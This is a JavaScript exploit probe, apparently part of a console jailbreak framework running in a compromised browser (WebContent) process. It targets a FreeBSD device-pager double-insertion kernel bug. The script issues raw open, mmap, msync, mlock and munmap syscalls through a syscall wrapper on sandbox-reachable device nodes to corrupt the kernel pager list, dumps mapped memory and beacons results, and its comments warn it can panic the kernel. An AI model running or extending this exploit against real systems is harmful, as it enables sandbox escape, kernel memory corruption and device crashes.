// probe219 — device-pager double-insertion (CVE-2026-49418) via msync(MS_INVALIDATE).
//
// Upstream regression test (FreeBSD-SA-26:37.vm, commit 2baf56862bfd):
//   open(dev); p = mmap(NULL, 0x4000, PROT_READ, MAP_SHARED, fd, 0);
//   mlock(p); munlock(p);
//   msync(p, MS_INVALIDATE);
//   mlock(p); munlock(p);      <- second fault re-inserts the page in devp_pglist
//   msync(p, MS_INVALIDATE);
//   mlock(p); munlock(p);
//   munmap(p);                 <- double free / queue corruption
//
// /dev/devstat is absent from the WebContent jail, so we use the other
// device-pager d_mmap nodes that are present and ungated:
//   /dev/hmd2_cmd (0666, d_open = ret 0, d_mmap = 0x808dbd00)
//   /dev/hmd_dist (0666, d_open = ret 0, d_mmap = 0x80c17250)
//   /dev/camera   (d_mmap = 0x80cd6c80, nprot must be 1 or 0x11)
//
// Rounds 0-3 are non-destructive (open/mmap/read/msync).  Round 4 runs the
// re-fault (mlock) and teardown, which is where the double-insertion corrupts
// the pager list.  If the kernel is unpatched this can panic the console.
const p219_SYS_OPEN = 5;
const p219_SYS_CLOSE = 6;
const p219_SYS_MUNMAP = 73;
const p219_SYS_MSYNC = 65;
const p219_SYS_MLOCK = 203;
const p219_SYS_MUNLOCK = 204;
const p219_SYS_MMAP = 477;

const p219_O_RDONLY = 0;
const p219_PROT_READ = 1;
const p219_MAP_SHARED = 1;
const p219_MS_INVALIDATE = 2;
const p219_MS_SYNC = 4;

const p219_PAGE = 0x4000;

globalThis.POC_ROUNDS = 5;
globalThis.POC_QUIET = false;

const p219_NAMES = ['/dev/hmd2_cmd', '/dev/hmd_dist', '/dev/camera'];
const p219_FDS = [];
const p219_MAPS = [];
const p219_READS = [];

let p219_paths = [];
let p219_buf = 0;

function p219_prev(index) {
  const prev = globalThis.POC_PREV;
  if (!prev || prev[index] === null || prev[index] === undefined) return null;
  const signed = BigInt.asIntN(64, prev[index]);
  if (signed < 0n || signed > BigInt(Number.MAX_SAFE_INTEGER)) return -1;
  return Number(signed);
}

function p219_str(text) {
  const p = malloc(text.length + 1);
  for (let i = 0; i < text.length; i++) write8(p + i, text.charCodeAt(i) & 0xff);
  write8(p + text.length, 0);
  return p;
}

function p219_hex(value) {
  if (value === null) return 'null';
  if (value < 0) return String(value);
  return '0x' + value.toString(16);
}

function p219_dump(addr, n) {
  try {
    return hex_bytes(read_memory(addr, n, 'P219_DUMP'));
  } catch (e) {
    return 'read=err';
  }
}

function poc_prepare() {
  for (const name of p219_NAMES) p219_paths.push(p219_str(name));
  p219_buf = malloc(0x20);
  for (let i = 0; i < 0x20; i++) write8(p219_buf + i, 0);
  globalThis.PROBE_OUTPUTS = [];
}

function poc_run() {
  const T = native_context.targets;
  const round = globalThis.POC_ROUND;

  if (round === 0) {
    return p219_paths.map((p, i) => ({
      rax: p219_SYS_OPEN,
      address: T.syscall_wrapper,
      args: [p, p219_O_RDONLY],
      tag: 'open' + i,
    }));
  }

  if (round === 1) {
    for (let i = 0; i < 3; i++) p219_FDS[i] = p219_prev(i + 1);
    return p219_FDS.map((fd, i) => ({
      rax: p219_SYS_MMAP,
      address: T.syscall_wrapper,
      args: [0, p219_PAGE, p219_PROT_READ, p219_MAP_SHARED, fd === null || fd < 0 ? -1 : fd, 0],
      tag: 'mmap' + i,
    }));
  }

  if (round === 2) {
    for (let i = 0; i < 3; i++) p219_MAPS[i] = p219_prev(i + 1);
    const plan = [];
    for (let i = 0; i < 3; i++) {
      const a = p219_MAPS[i];
      if (a !== null && a > 0x1000) {
        try {
          p219_READS[i] = p219_dump(a, 0x20);
        } catch (e) {
          p219_READS[i] = 'read=err';
        }
      } else {
        p219_READS[i] = 'n/a';
      }
    }
    beacon(
      'P219_MAP',
      p219_NAMES.map((n, i) => `${n.replace('/dev/', '')}:fd=${p219_FDS[i]}:va=${p219_hex(p219_MAPS[i])}:${p219_READS[i]}`).join('|'),
    );
    for (let i = 0; i < 3; i++) {
      const a = p219_MAPS[i];
      plan.push({
        rax: p219_SYS_MSYNC,
        address: T.syscall_wrapper,
        args: [a === null || a < 0 ? 0 : a, p219_PAGE, p219_MS_SYNC],
        tag: 'msync_sync' + i,
      });
    }
    return plan;
  }

  if (round === 3) {
    const sync = [p219_prev(1), p219_prev(2), p219_prev(3)];
    beacon('P219_MSYNC_SYNC', sync.map((v) => (v === null ? 'null' : v)).join(','));
    return p219_MAPS.map((a, i) => ({
      rax: p219_SYS_MSYNC,
      address: T.syscall_wrapper,
      args: [a === null || a < 0 ? 0 : a, p219_PAGE, p219_MS_INVALIDATE],
      tag: 'msync_inval' + i,
    }));
  }

  const inval = [p219_prev(1), p219_prev(2), p219_prev(3)];
  beacon('P219_MSYNC_INVAL', inval.map((v) => (v === null ? 'null' : v)).join(','));

  // Re-fault the first mapping that succeeded, then unmap.
  let target = -1;
  for (let i = 0; i < 3; i++) {
    if (p219_MAPS[i] !== null && p219_MAPS[i] > 0x1000) {
      target = i;
      break;
    }
  }
  if (target < 0) return [];
  const a = p219_MAPS[target];
  return [
    { rax: p219_SYS_MLOCK, address: T.syscall_wrapper, args: [a, p219_PAGE], tag: 'mlock' },
    { rax: p219_SYS_MUNLOCK, address: T.syscall_wrapper, args: [a, p219_PAGE], tag: 'munlock' },
    { rax: p219_SYS_MUNMAP, address: T.syscall_wrapper, args: [a, p219_PAGE], tag: 'munmap' },
  ];
}

function poc_done() {
  return globalThis.POC_ROUND + 1 >= 5;
}

function poc_finish() {
  const mlock = p219_prev(1);
  const munlock = p219_prev(2);
  const munmap = p219_prev(3);
  let post = 'n/a';
  let target = -1;
  for (let i = 0; i < 3; i++) {
    if (p219_MAPS[i] !== null && p219_MAPS[i] > 0x1000) {
      target = i;
      break;
    }
  }
  if (target >= 0) {
    try {
      post = p219_dump(p219_MAPS[target], 0x10);
    } catch (e) {
      post = 'read=err';
    }
  }
  beacon(
    'P219',
    `target=${target < 0 ? 'none' : p219_NAMES[target]}|mlock=${mlock === null ? 'null' : mlock}` +
      `|munlock=${munlock === null ? 'null' : munlock}|munmap=${munmap === null ? 'null' : munmap}|post=${post}`,
  );
}
